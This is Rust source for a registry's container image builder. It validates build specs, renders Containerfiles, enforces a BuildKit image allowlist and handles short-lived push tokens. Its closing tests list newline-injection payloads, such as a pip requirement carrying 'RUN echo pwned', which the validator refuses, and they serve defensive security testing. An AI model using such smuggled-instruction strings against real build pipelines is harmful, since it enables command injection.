        if k == SPEC_LABEL {
            return Err(invalid(format!("label {k} is reserved for the builder")));
        }
    }
    if let Some(u) = spec.user.as_deref() {
        if !user_re().is_match(u) {
            return Err(invalid(format!("user {u:?} is not a valid user[:group]")));
        }
    }
    if let Some(w) = spec.workdir.as_deref() {
        if !w.starts_with('/') || w.chars().any(|c| c.is_control() || c == '"' || c == '\\') {
            return Err(invalid(format!(
                "workdir {w:?} must be an absolute path without quotes"
            )));
        }
    }
    if spec.has_system_group() && spec.user.is_none() {
        return Err(invalid(
            "system packages install as root; set `user` to the account the image should run as afterwards",
        ));
    }
    if spec.multistage && !groups.iter().any(|g| g.manager == PackageManager::Pip) {
        warnings.push("multistage has no effect without a pip group".to_string());
    }
    if !spec.run.is_empty() {
        if !settings.allow_run {
            return Err(invalid(
                "raw RUN lines are not enabled on this instance (AK_IMAGE_BUILD_ALLOW_RUN)",
            ));
        }
        for r in &spec.run {
            if r.contains('\n') || r.trim().is_empty() {
                return Err(invalid("RUN lines must be single non-empty lines"));
            }
            if settings.base_allowlist.is_empty() {
                continue;
            }
            // An early error; BuildKit enforces it (`source_policy`).
            for (image, _) in image_sources(&format!("RUN {}", r.trim()))? {
                // The stage a multistage render adds.
                let is_stage = spec.multistage && image.eq_ignore_ascii_case("builder");
                if !is_stage && image != "scratch" && !settings.base_allowed(&image) {
                    return Err(invalid(format!(
                        "RUN line mounts image {image:?}, which is not under an allowed prefix ({})",
                        settings.base_allowlist.join(", ")
                    )));
                }
            }
        }
        warnings.push(
            "raw RUN lines are not reviewed by the builder; the scan gate is your check"
                .to_string(),
        );
    }
    Ok(warnings)
}

/// Double-quote a value for a Dockerfile `ENV`/`LABEL` line.
fn dq(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '$' => out.push_str("\\$"),
            _ => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Single-quote a package spec for a shell `RUN` line. Validation already
/// bounds the alphabet; the quoting is belt and braces.
fn sq(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// Where the builder stage installs pip packages in a multistage build, and
/// what the final image imports them from.
pub const PIP_STAGE_TARGET: &str = "/opt/ak/site-packages";

fn push_packages(out: &mut String, packages: &[String]) {
    for p in packages {
        out.push_str(" \\\n        ");
        out.push_str(&sq(p.trim()));
    }
}

/// The `RUN` line for one package group. `pip_target` is Some in the
/// builder stage of a multistage build.
fn render_group(
    out: &mut String,
    g: &PackageGroup,
    pip_index_url: Option<&str>,
    pip_target: Option<&str>,
) {
    match g.manager {
        PackageManager::Apt => {
            out.push_str(
                "RUN apt-get update \\\n    && apt-get install -y --no-install-recommends",
            );
            push_packages(out, &g.packages);
            out.push_str(" \\\n    && rm -rf /var/lib/apt/lists/*\n");
        }
        PackageManager::Dnf => {
            out.push_str("RUN dnf install -y --setopt=install_weak_deps=False");
            push_packages(out, &g.packages);
            out.push_str(" \\\n    && dnf clean all\n");
        }
        PackageManager::Microdnf => {
            out.push_str("RUN microdnf install -y --setopt=install_weak_deps=0");
            push_packages(out, &g.packages);
            out.push_str(" \\\n    && microdnf clean all\n");
        }
        PackageManager::Yum => {
            out.push_str("RUN yum install -y");
            push_packages(out, &g.packages);
            out.push_str(" \\\n    && yum clean all\n");
        }
        PackageManager::Apk => {
            out.push_str("RUN apk add --no-cache");
            push_packages(out, &g.packages);
            out.push('\n');
        }
        PackageManager::Conda => {
            out.push_str("RUN conda install -y");
            for c in &g.channels {
                out.push_str(&format!(" -c {}", sq(c)));
            }
            push_packages(out, &g.packages);
            out.push_str(" \\\n    && conda clean -afy\n");
        }
        PackageManager::Pip => {
            out.push_str("RUN pip install --no-cache-dir");
            if let Some(index) = pip_index_url.map(str::trim).filter(|u| !u.is_empty()) {
                out.push_str(&format!(" --index-url {}", sq(index)));
            }
            if let Some(target) = pip_target {
                out.push_str(&format!(" --target {}", target));
            }
            push_packages(out, &g.packages);
            out.push('\n');
        }
    }
}

/// Render the Containerfile for a validated spec. Deterministic: the same
/// spec (and instance settings) always yields the same bytes, so the
/// preview a user approved is exactly what gets built.
pub fn render_containerfile(spec: &ImageBuildSpec) -> String {
    render_containerfile_with(spec, None)
}

/// `render_containerfile` with the instance's pip index: when set, every
/// `pip install` is pinned to it so package egress goes through the
/// registry's own PyPI proxy rather than the public index.
pub fn render_containerfile_with(spec: &ImageBuildSpec, pip_index_url: Option<&str>) -> String {
    let spec_json = serde_json::to_string(spec).unwrap_or_default();
    let spec_label = format!("LABEL {}={}\n", dq(SPEC_LABEL), dq(&spec_json));

    if let Some(text) = spec.dockerfile.as_deref().filter(|d| !d.trim().is_empty()) {
        // The user's file, verbatim, plus the stamp that says what it was
        // built from. A trailing LABEL applies to the final stage.
        let mut out = String::from(text.trim_end());
        out.push('\n');
        out.push_str(&spec_label);
        return out;
    }

    let base = spec.base_image.trim();
    let groups = spec.groups();
    let has_pip = groups.iter().any(|g| g.manager == PackageManager::Pip);
    let multistage = spec.multistage && has_pip;

    let mut out = String::new();
    out.push_str("# syntax=docker/dockerfile:1\n");
    out.push_str("# Generated by Artifact Keeper's image builder from a structured spec.\n");
    out.push_str("# Do not edit: change the spec and rebuild.\n");
    if multistage {
        // The builder stage is discarded, so it always runs as root: bases
        // that run as a non-root user cannot
        // create the stage target otherwise, and the final stage copies the
        // result in as root before switching to the spec's user.
        out.push_str(&format!("FROM {} AS builder\nUSER root\n", base));
        // System groups run here too: a base without pip (ubi-minimal plus a
        // `python3-pip` group, say) needs them before the pip installs, and
        // the stage is discarded so the duplication costs nothing in the
        // final image.
        for g in groups.iter().filter(|g| g.manager.is_system()) {
            render_group(&mut out, g, pip_index_url, None);
        }
        for g in groups.iter().filter(|g| g.manager == PackageManager::Pip) {
            render_group(&mut out, g, pip_index_url, Some(PIP_STAGE_TARGET));
        }
        out.push('\n');
    }
    out.push_str(&format!("FROM {}\n", base));
    let mut switched_to_root = false;
    for g in &groups {
        if g.manager == PackageManager::Pip && multistage {
            continue;
        }
        if g.manager.is_system() && !switched_to_root {
            out.push_str("USER root\n");
            switched_to_root = true;
        }
        render_group(&mut out, g, pip_index_url, None);
    }
    if multistage {
        out.push_str(&format!("COPY --from=builder {0} {0}\n", PIP_STAGE_TARGET));
        out.push_str(&format!(
            "ENV PYTHONPATH={0}${{PYTHONPATH:+:$PYTHONPATH}}\n",
            PIP_STAGE_TARGET
        ));
        out.push_str(&format!("ENV PATH={0}/bin:$PATH\n", PIP_STAGE_TARGET));
    }
    for r in &spec.run {
        out.push_str(&format!("RUN {}\n", r.trim()));
    }
    for (k, v) in &spec.env {
        out.push_str(&format!("ENV {}={}\n", k, dq(v)));
    }
    for (k, v) in &spec.labels {
        out.push_str(&format!("LABEL {}={}\n", dq(k), dq(v)));
    }
    out.push_str(&spec_label);
    if let Some(w) = spec.workdir.as_deref() {
        out.push_str(&format!("WORKDIR {}\n", w));
    }
    if let Some(u) = spec.user.as_deref() {
        out.push_str(&format!("USER {}\n", u));
    }
    out
}

// ---------------------------------------------------------------------------
// Persistence
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, sqlx::FromRow)]
pub struct ImageBuildRecord {
    pub id: Uuid,
    pub repository_id: Uuid,
    pub image: String,
    pub tag: String,
    pub spec: serde_json::Value,
    pub containerfile: String,
    pub status: String,
    pub digest: Option<String>,
    pub error: Option<String>,
    pub requested_by: Option<Uuid>,
    pub requested_by_name: String,
    pub created_at: DateTime<Utc>,
    pub started_at: Option<DateTime<Utc>>,
    pub finished_at: Option<DateTime<Utc>>,
    pub log_bytes: i32,
}

const RECORD_COLUMNS: &str = "id, repository_id, image, tag, spec, containerfile, status, digest, error, requested_by, requested_by_name, created_at, started_at, finished_at, octet_length(log)::int AS log_bytes";

/// What `ImageBuildStore::insert` records for a queued build.
pub struct NewImageBuild<'a> {
    pub repository_id: Uuid,
    pub image: &'a str,
    pub tag: &'a str,
    pub spec: &'a ImageBuildSpec,
    pub containerfile: &'a str,
    pub requested_by: Option<Uuid>,
    pub requested_by_name: &'a str,
}

pub struct ImageBuildStore<'a> {
    db: &'a PgPool,
}

impl<'a> ImageBuildStore<'a> {
    pub fn new(db: &'a PgPool) -> Self {
        Self { db }
    }

    pub async fn insert(&self, new: NewImageBuild<'_>) -> Result<ImageBuildRecord> {
        let spec_json = serde_json::to_value(new.spec)?;
        let row = sqlx::query_as::<_, ImageBuildRecord>(sqlx::AssertSqlSafe(&*format!(
            "INSERT INTO image_builds (repository_id, image, tag, spec, containerfile, requested_by, requested_by_name)
             VALUES ($1, $2, $3, $4, $5, $6, $7) RETURNING {RECORD_COLUMNS}"
        )))
        .bind(new.repository_id)
        .bind(new.image)
        .bind(new.tag)
        .bind(spec_json)
        .bind(new.containerfile)
        .bind(new.requested_by)
        .bind(new.requested_by_name)
        .fetch_one(self.db)
        .await?;
        Ok(row)
    }

    pub async fn list(&self, repository_id: Uuid, limit: i64) -> Result<Vec<ImageBuildRecord>> {
        Ok(sqlx::query_as::<_, ImageBuildRecord>(sqlx::AssertSqlSafe(&*format!(
            "SELECT {RECORD_COLUMNS} FROM image_builds WHERE repository_id = $1 ORDER BY created_at DESC LIMIT $2"
        )))
        .bind(repository_id)
        .bind(limit)
        .fetch_all(self.db)
        .await?)
    }

    pub async fn get(&self, repository_id: Uuid, id: Uuid) -> Result<Option<ImageBuildRecord>> {
        Ok(
            sqlx::query_as::<_, ImageBuildRecord>(sqlx::AssertSqlSafe(&*format!(
                "SELECT {RECORD_COLUMNS} FROM image_builds WHERE repository_id = $1 AND id = $2"
            )))
            .bind(repository_id)
            .bind(id)
            .fetch_optional(self.db)
            .await?,
        )
    }

    pub async fn log(&self, repository_id: Uuid, id: Uuid) -> Result<Option<String>> {
        Ok(sqlx::query_scalar::<_, String>(
            "SELECT log FROM image_builds WHERE repository_id = $1 AND id = $2",
        )
        .bind(repository_id)
        .bind(id)
        .fetch_optional(self.db)
        .await?)
    }

    async fn mark_running(&self, id: Uuid) -> Result<()> {
        sqlx::query("UPDATE image_builds SET status = $2, started_at = NOW() WHERE id = $1")
            .bind(id)
            .bind(STATUS_RUNNING)
            .execute(self.db)
            .await?;
        Ok(())
    }

    async fn append_log(&self, id: Uuid, chunk: &str) -> Result<()> {
        sqlx::query("UPDATE image_builds SET log = left(log || $2, $3) WHERE id = $1")
            .bind(id)
            .bind(chunk)
            .bind(MAX_LOG_BYTES as i32)
            .execute(self.db)
            .await?;
        Ok(())
    }

    async fn finish(
        &self,
        id: Uuid,
        status: &str,
        digest: Option<&str>,
        error: Option<&str>,
    ) -> Result<()> {
        sqlx::query(
            "UPDATE image_builds SET status = $2, digest = $3, error = $4, finished_at = NOW() WHERE id = $1",
        )
        .bind(id)
        .bind(status)
        .bind(digest)
        .bind(error)
        .execute(self.db)
        .await?;
        Ok(())
    }

    async fn pushed_digest(
        &self,
        repository_id: Uuid,
        image: &str,
        tag: &str,
    ) -> Result<Option<String>> {
        Ok(sqlx::query_scalar::<_, String>(
            "SELECT manifest_digest FROM oci_tags WHERE repository_id = $1 AND name = $2 AND tag = $3",
        )
        .bind(repository_id)
        .bind(image)
        .bind(tag)
        .fetch_optional(self.db)
        .await?)
    }
}

// ---------------------------------------------------------------------------
// Running a build
// ---------------------------------------------------------------------------

static BUILD_SLOTS: OnceLock<Arc<Semaphore>> = OnceLock::new();

fn build_slots(max: usize) -> Arc<Semaphore> {
    BUILD_SLOTS
        .get_or_init(|| Arc::new(Semaphore::new(max)))
        .clone()
}

/// Everything a queued build needs to run detached from the request.
pub struct BuildJob {
    pub db: PgPool,
    pub config: Arc<crate::config::Config>,
    pub settings: ImageBuildSettings,
    pub record: ImageBuildRecord,
    pub repository_key: String,
    pub user_id: Uuid,
    pub username: String,
    /// The repositories the credential that started the build may touch.
    pub access: AccessScope,
}

/// The image reference buildkitd pushes to, as this registry's OCI API
/// names it: `<push host>/<repo key>/<image>:<tag>`.
pub fn push_reference(push_registry: &str, repo_key: &str, image: &str, tag: &str) -> String {
    format!("{push_registry}/{repo_key}/{image}:{tag}")
}

/// The docker `config.json` that lets buildkitd push as the requesting
/// user: Basic `<username>:<api token>`, which this registry's OCI auth
/// accepts (the token identifies the user; the username is informational).
pub fn docker_config_json(push_registry: &str, username: &str, token: &str) -> String {
    let auth = base64::engine::general_purpose::STANDARD.encode(format!("{username}:{token}"));
    serde_json::json!({ "auths": { push_registry: { "auth": auth } } }).to_string()
}

/// The buildctl invocation for a build.
pub fn buildctl_args(
    settings: &ImageBuildSettings,
    context_dir: &str,
    push_ref: &str,
) -> Vec<String> {
    let mut output = format!("type=image,name={push_ref},push=true,oci-mediatypes=true");
    if settings.registry_insecure {
        output.push_str(",registry.insecure=true");
    }
    vec![
        "--addr".to_string(),
        settings.buildkit_addr.clone().unwrap_or_default(),
        "build".to_string(),
        "--progress".to_string(),
        "plain".to_string(),
        "--frontend".to_string(),
        "dockerfile.v0".to_string(),
        "--local".to_string(),
        format!("context={context_dir}"),
        "--local".to_string(),
        format!("dockerfile={context_dir}"),
        "--opt".to_string(),
        "attest:provenance=mode=max".to_string(),
        "--output".to_string(),
        output,
    ]
}

/// The first BuildKit release, as (major, minor), whose daemon enforces a
/// source policy. An older one ignores the policy and reports no error.
const MIN_POLICY_BUILDKIT: (u64, u64) = (0, 11);

/// The images BuildKit may load for a build, or `None` when nothing has to be
/// enforced: no allowlist, or a file rendered without any user-written
/// Dockerfile text, whose only image was checked when it was submitted.
fn permitted_images(
    spec: &serde_json::Value,
    containerfile: &str,
    settings: &ImageBuildSettings,
) -> Result<Option<Vec<String>>> {
    let user_written = ImageBuildSpec::deserialize(spec)
        .map_or(true, |s| s.is_dockerfile_override() || !s.run.is_empty());
    if settings.base_allowlist.is_empty() || !user_written {
        return Ok(None);
    }
    let mut images = dockerfile_images(containerfile)?;
    images.retain(|image| settings.base_allowed(image));
    Ok(Some(images))
}

/// An image reference as BuildKit names it: with the registry, the `library/`
/// of a Docker official image, and a tag or digest.
fn full_reference(image: &str) -> String {
    let (registry, path) = match image.split_once('/') {
        Some((first, rest)) if first.contains(['.', ':']) || first == "localhost" => (first, rest),
        _ => ("docker.io", image),
    };
    let registry = if registry == "index.docker.io" {
        "docker.io"
    } else {
        registry
    };
    let library = if registry == "docker.io" && !path.contains('/') {
        "library/"
    } else {
        ""
    };
    let name = path.rsplit('/').next().unwrap_or(path);
    let tag = if name.contains([':', '@']) {
        ""
    } else {
        ":latest"
    };
    format!("{registry}/{library}{path}{tag}")
}

/// The BuildKit source policy that lets a build load `images` and no other.
///
/// The daemon applies it to every source of the build, after its own parser has
/// read the Dockerfile, so it holds where [`dockerfile_images`] misreads a
/// file. That includes the image a `# syntax=` line names. The last matching
/// rule wins, so everything the later rules do not name is denied.
///
/// `ADD` from a URL or a Git repository stays allowed: neither is an image, and
/// a `RUN` line can download the same.
fn source_policy(images: &[String]) -> serde_json::Value {
    const DIGEST: &str = "(@sha256:[a-f0-9]{64})?$";
    let rule = |action: &str, pattern: String| {
        serde_json::json!({
            "action": action,
            "selector": { "identifier": pattern, "match_type": "REGEX" },
        })
    };
    let mut rules = vec![
        rule("DENY", ".*".to_string()),
        rule("ALLOW", "^local://".to_string()),
        rule("ALLOW", "^(https?|git)://".to_string()),
        // The frontend `check_directives` accepts.
        rule(
            "ALLOW",
            format!(r"^docker-image://docker\.io/docker/dockerfile(:[A-Za-z0-9_.-]+)?{DIGEST}"),
        ),
    ];
    rules.extend(images.iter().map(|image| {
        let reference = full_reference(image);
        // Dockerfile frontends before 1.6 leave out an implied `:latest` once
        // they have added the digest.
        let (name, tag) = match reference.strip_suffix(":latest") {
            Some(name) => (name, "(:latest)?"),
            None => (reference.as_str(), ""),
        };
        let name = regex::escape(name);
        rule("ALLOW", format!("^docker-image://{name}{tag}{DIGEST}"))
    }));
    serde_json::json!({ "version": 1, "rules": rules })
}

/// The daemon's version from `buildctl debug info`, whose first line reads
/// `BuildKit: github.com/moby/buildkit v0.33.1 <commit>`.
fn buildkit_version(info: &str) -> Option<(u64, u64)> {
    let line = info.lines().find_map(|l| l.strip_prefix("BuildKit:"))?;
    let version = line.split_whitespace().nth(1)?.strip_prefix('v')?;
    let mut parts = version.split('.');
    Some((parts.next()?.parse().ok()?, parts.next()?.parse().ok()?))
}

/// `buildctl` without the server's OpenTelemetry settings. With them it builds
/// an exporter of its own, and a malformed `OTEL_EXPORTER_OTLP_HEADERS` is then
/// quoted on stderr, which goes into the build log.
fn buildctl_command(settings: &ImageBuildSettings) -> tokio::process::Command {
    let mut cmd = tokio::process::Command::new(&settings.buildctl_path);
    for (name, _) in std::env::vars_os() {
        if name.to_string_lossy().starts_with("OTEL_") {
            cmd.env_remove(name);
        }
    }
    cmd
}

/// Refuse a daemon that would ignore a source policy, or whose version is not
/// known. (A daemon older than 0.11 does not answer `debug info` at all.)
async fn require_policy_support(settings: &ImageBuildSettings) -> Result<()> {
    let mut cmd = buildctl_command(settings);
    cmd.arg("--addr")
        .arg(settings.buildkit_addr.as_deref().unwrap_or_default())
        .args(["debug", "info"])
        .stdin(Stdio::null())
        .kill_on_drop(true);
    let output = tokio::time::timeout(Duration::from_secs(30), cmd.output())
        .await
        .map_err(|_| {
            AppError::ServiceUnavailable(
                "buildkitd did not report its version within 30 seconds".to_string(),
            )
        })?
        .map_err(|e| {
            AppError::ServiceUnavailable(format!("could not start {}: {e}", settings.buildctl_path))
        })?;
    let version = buildkit_version(&String::from_utf8_lossy(&output.stdout));
    if output.status.success() && version.is_some_and(|v| v >= MIN_POLICY_BUILDKIT) {
        return Ok(());
    }
    let (major, minor) = MIN_POLICY_BUILDKIT;
    let found = match version {
        Some((major, minor)) => format!("it reports {major}.{minor}"),
        None => format!(
            "its version could not be read: {}",
            String::from_utf8_lossy(&output.stderr).trim()
        ),
    };
    Err(AppError::ServiceUnavailable(format!(
        "AK_IMAGE_BUILD_BASE_ALLOWLIST needs buildkitd {major}.{minor} or newer for this build; {found}"
    )))
}

/// Spawn `cmd` and stream its stdout and stderr, line by line, to `sink`
/// in batches of roughly one second so a reader can follow along; stop and
/// kill it at `timeout`. Returns the exit status; a spawn failure, the
/// timeout and a wait failure are errors with the message the build row
/// records.
pub(crate) async fn stream_child<F, Fut>(
    cmd: &mut tokio::process::Command,
    timeout: Duration,
    mut sink: F,
) -> Result<std::process::ExitStatus>
where
    F: FnMut(String) -> Fut,
    Fut: std::future::Future<Output = Result<()>>,
{
    let program = cmd.as_std().get_program().to_string_lossy().into_owned();
    let mut child = cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| AppError::ServiceUnavailable(format!("could not start {program}: {e}")))?;

    let (tx, mut rx) = mpsc::unbounded_channel::<String>();
    if let Some(out) = child.stdout.take() {
        let tx = tx.clone();
        tokio::spawn(async move {
            let mut lines = BufReader::new(out).lines();
            while let Ok(Some(line)) = lines.next_line().await {
                if tx.send(line).is_err() {
                    break;
                }
            }
        });
    }
    if let Some(err) = child.stderr.take() {
        let tx = tx.clone();
        tokio::spawn(async move {
            let mut lines = BufReader::new(err).lines();
            while let Ok(Some(line)) = lines.next_line().await {
                if tx.send(line).is_err() {
                    break;
                }
            }
        });
    }
    // Only the readers hold senders now, so `recv` returns `None` exactly
    // when both pipes have reached EOF.
    drop(tx);

    let deadline = tokio::time::Instant::now() + timeout;
    let mut pending = String::new();
    let mut flush_tick = tokio::time::interval(Duration::from_secs(1));
    let mut drained = false;
    // `Child::wait` is cancellation-safe, so it can be re-created on every
    // select iteration; the timeout arm then still owns `child` to kill it.
    let status = loop {
        tokio::select! {
            line = rx.recv(), if !drained => {
                match line {
                    Some(l) => { pending.push_str(&l); pending.push('\n'); }
                    None => drained = true,
                }
            }
            _ = flush_tick.tick() => {
                if !pending.is_empty() {
                    sink(std::mem::take(&mut pending)).await?;
                }
            }
            res = child.wait() => {
                break res;
            }
            _ = tokio::time::sleep_until(deadline) => {
                let _ = child.start_kill();
                // Keep whatever the process said before it was stopped.
                if !pending.is_empty() {
                    let _ = sink(std::mem::take(&mut pending)).await;
                }
                return Err(AppError::Internal(format!(
                    "build exceeded {} seconds and was stopped",
                    timeout.as_secs()
                )));
            }
        }
    };
    // The child exiting does not mean its output has been read: keep
    // receiving until both readers hit EOF (closing the channel first would
    // make a reader that is still behind drop its lines, #4201). Bounded by
    // the build deadline in case a leftover grandchild holds a pipe open.
    while !drained {
        match tokio::time::timeout_at(deadline, rx.recv()).await {
            Ok(Some(l)) => {
                pending.push_str(&l);
                pending.push('\n');
            }
            Ok(None) | Err(_) => drained = true,
        }
    }
    if !pending.is_empty() {
        sink(pending).await?;
    }
    status.map_err(|e| AppError::Internal(format!("waiting for {program}: {e}")))
}

/// Drive one build to completion, writing progress to the row. Never
/// returns an error to the caller (there is none — it runs detached); every
/// failure lands on the row as `status = failed` with `error` set.
pub async fn run_build(job: BuildJob) {
    let id = job.record.id;
    let store = ImageBuildStore::new(&job.db);
    let slots = build_slots(job.settings.max_concurrent);
    let _permit = match slots.acquire_owned().await {
        Ok(p) => p,
        Err(_) => {
            let _ = store
                .finish(id, STATUS_FAILED, None, Some("build queue closed"))
                .await;
            return;
        }
    };
    if let Err(e) = store.mark_running(id).await {
        tracing::warn!(build = %id, "image build: could not mark running: {e}");
    }
    match run_build_inner(&job, &store).await {
        Ok(digest) => {
            let _ = store
                .append_log(
                    id,
                    &format!(
                        "\n== pushed {} ==\n",
                        digest.as_deref().unwrap_or("(digest unknown)")
                    ),
                )
                .await;
            let _ = store
                .finish(id, STATUS_SUCCEEDED, digest.as_deref(), None)
                .await;
        }
        Err(e) => {
            let msg = failure_message(&e);
            let _ = store
                .append_log(id, &format!("\n== build failed: {msg} ==\n"))
                .await;
            let _ = store.finish(id, STATUS_FAILED, None, Some(&msg)).await;
        }
    }
}

/// The message a failed build records: the error's own text, without the
/// `Internal error:` / `Service unavailable:` prefix `AppError`'s `Display`
/// adds for HTTP responses, since this one is read from the build row.
fn failure_message(e: &AppError) -> String {
    match e {
        AppError::Internal(m) | AppError::ServiceUnavailable(m) => m.clone(),
        other => other.to_string(),
    }
}

/// How long the push credential outlives the build timeout, for the steps
/// around the `buildctl` run.
const PUSH_TOKEN_MARGIN: Duration = Duration::from_secs(300);

/// Narrow a freshly minted push token to the build it is for: the repository
/// restriction of the credential that started it (GHSA-9g9h-4hm3-qrq5), and an
/// expiry just past the build timeout, so that a token whose revocation never
/// ran (the backend stopped) does not stay live for a day.
async fn narrow_push_token(job: &BuildJob, token_id: Uuid) -> Result<()> {
    if let AccessScope::Restricted(ids) = &job.access {
        // An empty selector would mean "unrestricted".
        if ids.is_empty() {
            return Err(AppError::Authorization(
                "the credential that started this build may not access any repository".to_string(),
            ));
        }
        store_token_selector(&job.db, token_id, &inherited_token_selector(ids)).await?;
    }
    let lifetime = job.settings.timeout.min(Duration::from_secs(86_400)) + PUSH_TOKEN_MARGIN;
    let expires_at = Utc::now() + chrono::Duration::seconds(lifetime.as_secs() as i64);
    sqlx::query("UPDATE api_tokens SET expires_at = LEAST(expires_at, $1) WHERE id = $2")
        .bind(expires_at)
        .bind(token_id)
        .execute(&job.db)
        .await?;
    Ok(())
}

async fn run_build_inner(job: &BuildJob, store: &ImageBuildStore<'_>) -> Result<Option<String>> {
    let settings = &job.settings;
    let push_registry = settings.push_registry.as_deref().ok_or_else(|| {
        AppError::ServiceUnavailable("image builds are not configured".to_string())
    })?;
    let workdir = tempfile::Builder::new()
        .prefix("ak-image-build-")
        .tempdir()
        .map_err(|e| AppError::Internal(format!("temp dir: {e}")))?;
    let context_dir = workdir.path().join("context");
    let config_dir = workdir.path().join("docker");
    tokio::fs::create_dir_all(&context_dir).await?;
    tokio::fs::create_dir_all(&config_dir).await?;
    tokio::fs::write(
        context_dir.join("Dockerfile"),
        job.record.containerfile.as_bytes(),
    )
    .await?;

    // Beside the context, not in it: the build must not see or change it.
    let policy_file = workdir.path().join("source-policy.json");
    let images = permitted_images(&job.record.spec, &job.record.containerfile, settings)?;
    if let Some(images) = &images {
        require_policy_support(settings).await?;
        tokio::fs::write(&policy_file, source_policy(images).to_string()).await?;
    }

    // The push credential: a short-lived API token for the requesting user,
    // revoked when the build ends whatever happened.
    let auth_service = AuthService::new(job.db.clone(), job.config.clone());
    let (token, token_id) = auth_service
        .generate_api_token(
            job.user_id,
            &format!("image-build {}", job.record.id),
            vec!["write:artifacts".to_string(), "read:artifacts".to_string()],
            Some(1),
        )
        .await?;
    let result = match narrow_push_token(job, token_id).await {
        Ok(()) => {
            let policy_file = images.is_some().then_some(policy_file.as_path());
            build_and_push(
                job,
                store,
                push_registry,
                &context_dir,
                &config_dir,
                policy_file,
                &token,
            )
            .await
        }
        Err(e) => Err(e),
    };
    if let Err(e) = auth_service.revoke_api_token(token_id, job.user_id).await {
        tracing::warn!(build = %job.record.id, "image build: could not revoke push token: {e}");
    }
    result
}

/// The part of a build that runs while its push credential is live: hand
/// `token` to `buildctl` and wait for it. The caller revokes the token whatever
/// this returns.
async fn build_and_push(
    job: &BuildJob,
    store: &ImageBuildStore<'_>,
    push_registry: &str,
    context_dir: &Path,
    config_dir: &Path,
    policy_file: Option<&Path>,
    token: &str,
) -> Result<Option<String>> {
    let settings = &job.settings;
    tokio::fs::write(
        config_dir.join("config.json"),
        docker_config_json(push_registry, &job.username, token),
    )
    .await?;

    let push_ref = push_reference(
        push_registry,
        &job.repository_key,
        &job.record.image,
        &job.record.tag,
    );
    let mut args = buildctl_args(settings, &context_dir.to_string_lossy(), &push_ref);
    if let Some(policy_file) = policy_file {
        args.push("--source-policy-file".to_string());
        args.push(policy_file.to_string_lossy().into_owned());
    }
    store
        .append_log(
            job.record.id,
            &format!(
                "== image build {} ==\nbase: {}\ntarget: {}\nbuildkit: {}\n\n",
                job.record.id,
                job.record
                    .spec
                    .get("base_image")
                    .and_then(|v| v.as_str())
                    .unwrap_or("?"),
                push_ref,
                settings.buildkit_addr.as_deref().unwrap_or("?")
            ),
        )
        .await?;

    let mut cmd = buildctl_command(settings);
    cmd.args(&args).env("DOCKER_CONFIG", config_dir).env(
        "BUILDKIT_HOST",
        settings.buildkit_addr.as_deref().unwrap_or_default(),
    );
    let build_id = job.record.id;
    let status = stream_child(&mut cmd, settings.timeout, |chunk| async move {
        store.append_log(build_id, &chunk).await
    })
    .await?;
    if !status.success() {
        return Err(AppError::Internal(format!(
            "buildctl exited with {}",
            status
                .code()
                .map(|c| c.to_string())
                .unwrap_or_else(|| "a signal".to_string())
        )));
    }
    store
        .pushed_digest(job.record.repository_id, &job.record.image, &job.record.tag)
        .await
}

#[cfg(ak_test_shard = "services-1")]
#[cfg(test)]
mod tests {
    use super::*;

    fn settings() -> ImageBuildSettings {
        ImageBuildSettings {
            buildkit_addr: Some("tcp://buildkitd:1234".into()),
            buildctl_path: "buildctl".into(),
            push_registry: Some("registry:8080".into()),
            registry_insecure: true,
            base_allowlist: vec!["python:".into(), "registry:8080/".into()],
            allow_run: false,
            allow_dockerfile: false,
            timeout: Duration::from_secs(60),
            max_concurrent: 1,
            admin_only: true,
            pip_index_url: None,
        }
    }

    fn spec() -> ImageBuildSpec {
        ImageBuildSpec {
            base_image: "python:3.12-slim".into(),
            apt: vec!["libgomp1".into()],
            conda: vec!["samtools=1.20".into()],
            conda_channels: vec!["bioconda".into(), "conda-forge".into()],
            pip: vec!["scanpy==1.10.2".into(), "polars>=1.9".into()],
            env: BTreeMap::from([
                ("OMP_NUM_THREADS".into(), "1".into()),
                ("GREETING".into(), "say \"hi\" $USER".into()),
            ]),
            labels: BTreeMap::from([("team".into(), "a".into())]),
            user: Some("app".into()),
            workdir: Some("/home/app".into()),
            run: vec![],
            ..Default::default()
        }
    }

    fn group(manager: PackageManager, pkgs: &[&str]) -> PackageGroup {
        PackageGroup {
            manager,
            packages: pkgs.iter().map(|p| p.to_string()).collect(),
            channels: vec![],
        }
    }

    /// GHSA-59mx-6fq9-pp9p: a pip requirement carrying a line terminator
    /// (inside the extras bracket or around a comparator) must be refused.
    /// The renderer writes each requirement into a `RUN pip install` line, and
    /// the Containerfile parser ends an instruction at any unescaped newline,
    /// so a newline in a requirement would start a new instruction (`RUN ...`)
    /// even with `AK_IMAGE_BUILD_ALLOW_RUN=false`. Checked through both the
    /// legacy `pip` field and a `packages` group.
    #[test]
    fn pip_requirement_with_a_line_terminator_is_refused() {
        let mut permissive = settings();
        permissive.base_allowlist.clear();
        assert!(!permissive.allow_run);
        let payloads = [
            "foo[a\nRUN echo pwned]",
            "foo[a,\nRUN echo pwned]",
            "foo[a\r\nRUN echo pwned]",
            "foo[a\rRUN echo pwned]",
            "foo ==\n1.0",
            "foo==1.0 ,\n>=0.9",
            "foo[a\u{0b}RUN echo pwned]",
            "foo[a\u{0c}RUN echo pwned]",
        ];
        for p in payloads {
            let legacy = ImageBuildSpec {
                base_image: "python:3.12".into(),
                pip: vec![p.to_string()],
                ..Default::default()
            };
            assert!(
                validate_spec(&legacy, &permissive).is_err(),
                "legacy pip field must refuse {p:?}"
            );
            let grouped = ImageBuildSpec {
                base_image: "python:3.12".into(),
                packages: vec![group(PackageManager::Pip, &[p])],
                ..Default::default()
            };
            assert!(
                validate_spec(&grouped, &permissive).is_err(),
                "pip group must refuse {p:?}"
            );
        }
        // The legitimate spellings the regex exists for still validate.
        for ok in ["foo[a, b]", "foo >= 1.0, < 2", "foo[a]==1.0", " foo==1 "] {
            let s = ImageBuildSpec {
                base_image: "python:3.12".into(),
                pip: vec![ok.to_string()],
                ..Default::default()
            };
            assert!(validate_spec(&s, &permissive).is_ok(), "{ok:?}");
        }
